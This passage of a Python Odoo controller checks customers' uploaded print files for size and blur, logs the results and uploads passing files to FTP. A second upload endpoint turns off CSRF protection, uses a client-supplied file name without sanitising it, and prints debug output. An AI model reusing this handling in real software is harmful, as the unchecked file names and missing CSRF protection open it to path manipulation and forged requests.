                'redirect_url': '/my/checkout-orders?order_prefix=A',
            }, status=403)

        width = (line.product_width or '').strip()
        height = (line.product_height or '').strip()
        if not width or not height:
            return self._json_response({
                'success': False,
                'message': '此訂單項目沒有設定尺寸，無法檢測',
            }, status=400)

        upload_filename = self._build_ai_check_base_filename(upload_file.filename, line)
        upload_folder = self._resolve_checkout_upload_folder(order)
        _, file_extension = os.path.splitext(upload_file.filename or '')
        file_content = upload_file.read()
        check_filename = upload_filename
        check_mode = (request.params.get('check_mode') or '').strip()

        if check_mode == 'multi_artboard':
            check_result = self.check_multi_artboard_ai(file_content, file_extension)
        else:
            check_result = self.check_image(
                file_content,
                file_extension,
                check_filename,
                expected_width=width,
                expected_height=height,
            )

        if not check_result.get('success'):
            self._create_ai_check_log(
                status='failed',
                message=check_result.get('error', '檔案檢測失敗'),
                upload_file=upload_file,
                check_filename=check_filename,
                image_info=check_result.get('image_info'),
                input_width=width,
                input_height=height,
            )
            return self._json_response({
                'success': False,
                'message': check_result.get('error', '檔案檢測失敗'),
                'errors': check_result.get('errors', []),
                'image_info': check_result.get('image_info'),
                'checked_filename': check_filename,
                'upload_filename': upload_filename,
            }, status=200)

        confirm_blur_upload = self._is_truthy_param('confirm_blur_upload')
        if check_mode == 'multi_artboard':
            extra_check_result = {'success': True}
        elif confirm_blur_upload:
            extra_check_result = {
                'success': False,
                'message': '客戶確認上傳',
                'blur_check': {'skipped': True, 'reason': 'customer_confirmed_upload'},
            }
        else:
            extra_check_result = self._my_ai_check_extra_validation(
                file_content=file_content,
                file_extension=file_extension,
                line=line,
                order=order,
                upload_filename=upload_filename,
            )
        if not extra_check_result.get('success'):
            blur_image_info = dict(check_result.get('image_info') or {})
            if extra_check_result.get('image_info'):
                blur_image_info.update(extra_check_result.get('image_info'))
            if not confirm_blur_upload:
                self._create_ai_check_log(
                    status='failed',
                    message=extra_check_result.get('message', '檔案未通過 /my/ai-check 額外檢測'),
                    upload_file=upload_file,
                    check_filename=check_filename,
                    image_info=blur_image_info,
                    input_width=width,
                    input_height=height,
                )
                return self._json_response({
                    'success': False,
                    'can_confirm_upload': True,
                    'message': extra_check_result.get('message', '檔案未通過 /my/ai-check 額外檢測'),
                    'errors': extra_check_result.get('errors', []),
                    'image_info': blur_image_info,
                    'blur_check': extra_check_result.get('blur_check'),
                    'checked_filename': check_filename,
                    'upload_filename': upload_filename,
                }, status=200)

        image_info = {k: v for k, v in check_result.items() if k != 'success'}
        uploader = request.env['upload.model']
        upload_success = uploader.upload_to_ftp(file_content, upload_filename, upload_folder)
        if not upload_success:
            self._create_ai_check_log(
                status='failed',
                message='檔案檢測通過，但 FTP 上傳失敗',
                upload_file=upload_file,
                check_filename=check_filename,
                image_info=image_info,
                input_width=width,
                input_height=height,
            )
            return self._json_response({
                'success': False,
                'message': '檔案檢測通過，但 FTP 上傳失敗',
                'checked_filename': check_filename,
                'upload_filename': upload_filename,
                'image_info': image_info,
            }, status=200)

        line.sudo().write({
            'image_url': upload_filename,
        })
        if confirm_blur_upload and not extra_check_result.get('success'):
            success_message = '檔案檢測通過並已上傳'
            log_message = '客戶確認後上傳（模糊檢測未通過）'
        else:
            success_message = '檔案檢測通過並已上傳'
            log_message = success_message
        self._create_ai_check_log(
            status='success',
            message=log_message,
            upload_file=upload_file,
            check_filename=check_filename,
            image_info=image_info,
            input_width=width,
            input_height=height,
        )
        self._notify_customer_upload_success(
            customer_name=request.params.get('customer_name', '').strip() or partner.display_name or partner.name,
            partner_id=partner.id,
            order_name=order.name,
            checkout_id=order.id,
            filename=upload_filename,
            upload_source='ai_check',
        )
        return self._json_response({
            'success': True,
            'message': success_message,
            'checked_filename': check_filename,
            'upload_filename': upload_filename,
            'upload_folder': upload_folder,
            'image_info': image_info,
            'blur_check': extra_check_result.get('blur_check'),
            'confirmed_despite_blur': bool(confirm_blur_upload and not extra_check_result.get('success')),
        }, status=200)

    @http.route('/dtsc/payment_upload_file', type='http', auth='user', methods=['POST'], csrf=False)
    def test_endpoint(self, **kwargs):

        print('Upload file method called')

        file_content = request.httprequest.files.get('custom_file')
        user_filename = request.params.get('filename', '')
        print(f'user_filename: {user_filename}')
        if file_content:
            # 安全獲取上傳文件的實際文件名
            original_filename = file_content.filename

            # 提取上傳文件的擴展名
            _, file_extension = os.path.splitext(original_filename)

            # 獲取用戶指定的文件名和檔案夾
            user_filename = request.params.get('filename', '')
            # folder = request.params.get('folder', '其它')
            current_user = request.env.user
            folder = current_user.name if current_user else '其它'

            if user_filename == "false":
                user_filename = ""
            if folder == "false":
                folder = "其它"

            # 直接使用前端传递的自定义文件名，不再重新生成
            if user_filename and user_filename.strip():
                new_filename = user_filename.strip()
                print(f'使用前端自定义檔案名稱: {new_filename}')
            else:
                # 备用方案：如果前端没有传递文件名，使用原始文件名
                current_time = datetime.datetime.now().strftime("%Y-%m-%d_%H-%M-%S")
                new_filename = f"{current_time}-{original_filename}"
                print(f'使用備用檔案名稱: {new_filename}')

            # 讀取文件內容
            file_content = file_content.read()
            print("File content preview:", file_content[:10])

            print(f'Received file: {new_filename} in folder: {folder}')

            # uploader = UploadModel()
            uploader = request.env['upload.model']
            success = uploader.upload_to_ftp(
                file_content, new_filename, folder)
            if success:
                print('File uploaded successfully')
                return Response(json.dumps({'success': True, 'message': 'File uploaded successfully', 'filename': new_filename}), content_type='application/json;charset=utf-8', status=200)
            else:
                print('File upload failed——27')
                return Response(json.dumps({'success': False, 'message': 'File upload failed'}), content_type='application/json;charset=utf-8', status=200)
        else:
            return Response(json.dumps({'success': False, 'message': 'No file provided'}), content_type='application/json;charset=utf-8', status=400)
